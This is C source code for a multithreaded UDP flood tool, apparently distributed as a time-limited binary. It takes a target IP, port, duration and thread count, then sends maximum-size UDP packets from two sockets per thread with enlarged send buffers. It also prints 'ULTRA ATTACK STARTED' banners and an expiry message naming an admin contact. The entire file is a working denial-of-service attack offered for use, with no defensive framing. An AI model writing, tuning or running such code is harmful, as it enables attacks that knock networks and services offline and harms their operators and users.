#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <time.h>
#include <pthread.h>
#include <unistd.h>

// --- Configuration ---
#define EXPIRE_YEAR 2026
#define EXPIRE_MONTH 5
#define EXPIRE_DAY 30
#define PACKET_SIZE 65507 

// --- 1MB Binary Size Booster ---
// Isse file ka size 1MB ke aas-pass ho jayega
unsigned char binary_weight[1024 * 1024] = { 0x4b, 0x49, 0x4e, 0x47 }; 

struct attack_data {
    char *ip;
    int port;
    int duration;
};

void check_expiry() {
    struct tm expire_time = {0};
    expire_time.tm_year = EXPIRE_YEAR - 1900;
    expire_time.tm_mon = EXPIRE_MONTH - 1;
    expire_time.tm_mday = EXPIRE_DAY;

    if (difftime(mktime(&expire_time), time(NULL)) <= 0) {
        printf("\033[1;31m[-] BINARY EXPIRED! CONTACT ADMIN @pradeep9093.\033[0m\n");
        exit(1);
    }
}

// --- Multi-Socket Aggressive Attack ---
void *attack(void *arg) {
    struct attack_data *data = (struct attack_data *)arg;
    struct sockaddr_in server_addr;
    
    // Multiple Sockets per thread for more power
    int sock1 = socket(AF_INET, SOCK_DGRAM, 0);
    int sock2 = socket(AF_INET, SOCK_DGRAM, 0);
    
    char *payload = malloc(PACKET_SIZE);
    memset(payload, 0xFF, PACKET_SIZE); // Maximum hex value for heavy load

    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(data->port);
    server_addr.sin_addr.s_addr = inet_addr(data->ip);

    // Socket buffer optimization
    int sndbuf = 2 * 1024 * 1024; // 2MB
    setsockopt(sock1, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    setsockopt(sock2, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    time_t end_time = time(NULL) + data->duration;

    while (time(NULL) < end_time) {
        // Double hitting from a single thread
        sendto(sock1, payload, PACKET_SIZE, 0, (struct sockaddr *)&server_addr, sizeof(server_addr));
        sendto(sock2, payload, PACKET_SIZE, 0, (struct sockaddr *)&server_addr, sizeof(server_addr));
    }

    free(payload);
    close(sock1);
    close(sock2);
    return NULL;
}

int main(int argc, char *argv[]) {
    binary_weight[0] = 0x58; // Just to keep the junk data in binary
    
    check_expiry();

    if (argc != 5) {
        printf("\n\033[1;37mUsage: ./king <IP> <PORT> <TIME> <THREADS>\033[0m\n");
        return 1;
    }

    char *ip = argv[1];
    int port = atoi(argv[2]);
    int duration = atoi(argv[3]);
    int threads_count = atoi(argv[4]);

    struct attack_data data = {ip, port, duration};
    pthread_t threads[threads_count];

    printf("\n\033[1;31m[!] ULTRA ATTACK STARTED [!]\033[0m\n");
    printf("\033[1;32mTarget: %s:%d | Threads: %d | Size: 1MB\033[0m\n", ip, port, threads_count);

    for (int i = 0; i < threads_count; i++) {
        pthread_create(&threads[i], NULL, attack, &data);
    }

    for (int i = 0; i < threads_count; i++) {
        pthread_join(threads[i], NULL);
    }

    printf("\n\033[1;34m[+] Attack Completed.\033[0m\n");
    return 0;
}
